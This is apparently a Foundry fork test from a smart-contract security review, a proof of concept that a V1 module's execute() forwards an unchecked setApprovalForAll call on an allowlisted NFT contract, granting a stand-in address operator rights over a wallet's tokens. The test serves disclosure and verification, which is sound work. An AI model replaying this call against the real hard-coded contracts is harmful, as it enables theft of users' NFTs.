// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
// Polydash Blockchain Security review: V1 module 0xEf35…B20e has the same unparsed-selector gap (fork, read-only).
import {Test} from "forge-std/Test.sol";

interface IV1 {
    function execute(address, address, uint256, bytes calldata, uint8) external;
}

interface I721 {
    function isApprovedForAll(address, address) external view returns (bool);
}

contract SkV1GapFork is Test {
    address constant V1 = 0xEf35250C21308e7d8D57FF1c5a7A5cA5802fB20e;
    address constant PDGFUND = 0x7C1D31629AC68AebE83F230eDbc7eacFC26285ef;
    address constant W = 0x087c7c01229edf323A2b40dde472a8A2a6F0BDD5;
    address constant K = 0x87865DeF2f1db8E8f4D0F07BD2D8bA719e82536A;

    function test_fork_V1_setApprovalForAll_onAllowlistedPDGFUND_GAP() public {
        string memory rpc = vm.envOr("FORK_RPC", string(""));
        if (bytes(rpc).length == 0) return;
        vm.createSelectFork(rpc);
        vm.prank(K);
        IV1(V1).execute(W, PDGFUND, 0, abi.encodeWithSelector(bytes4(0xa22cb465), address(0xBEEF), true), 0);
        assertTrue(I721(PDGFUND).isApprovedForAll(W, address(0xBEEF)));
    }
}
